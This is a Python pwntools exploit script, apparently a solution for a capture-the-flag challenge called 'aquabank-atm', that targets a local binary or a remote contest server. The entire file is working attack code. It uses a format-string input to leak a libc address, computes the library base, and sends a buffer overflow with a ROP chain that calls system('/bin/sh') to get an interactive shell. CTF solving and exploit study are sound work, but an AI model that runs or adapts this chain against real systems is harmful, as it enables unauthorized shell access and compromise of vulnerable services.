#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./aquabank-atm_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.arch = 'amd64'

OFFSET_TO_RIP = 136

def conn():
    if args.REMOTE:
        return remote('offsec.m0lecon.it', 13552)
    else:
        return process(elf.path)

p = conn()
context.gdb_binary = "pwndbg"
context.terminal =["ptyxis", "--"]

gdbscript_config = """
b *withdraw
continue
"""

# gdb.attach(p, gdbscript=gdbscript_config)

p.recvuntil(b'> ')
p.sendline(b'1')
p.recvuntil(b'note: ')
p.sendline(b'%13$lx')

p.recvuntil(b'> ')
p.sendline(b'2')
p.recvuntil(b'--- Your customer note ---\n')

leak = p.recvline().strip().decode()
libc.address = int(leak, 16) - 122 - libc.symbols['__libc_start_call_main']
log.info(f"Libc Base Address: {hex(libc.address)}")
sys_addr = libc.symbols['system']
rop = ROP(libc)
rdi_gadget = rop.find_gadget(['pop rdi', 'ret'])[0]
ret_gadget = rop.find_gadget(['ret'])[0]
bin_sh = next(libc.search(b"/bin/sh\x00"))

p.recvuntil(b'> ')
p.sendline(b'3')
p.recvuntil(b'account: ')
p.sendline(b"A")
p.recvuntil(b'Amount: ')
p.sendline(b"B")
p.recvuntil(b"(be brief):")

payload = flat(
    b"A"*OFFSET_TO_RIP,
    p64(ret_gadget),
    p64(rdi_gadget),
    p64(bin_sh),
    p64(sys_addr)
)

p.sendline(payload)
p.interactive()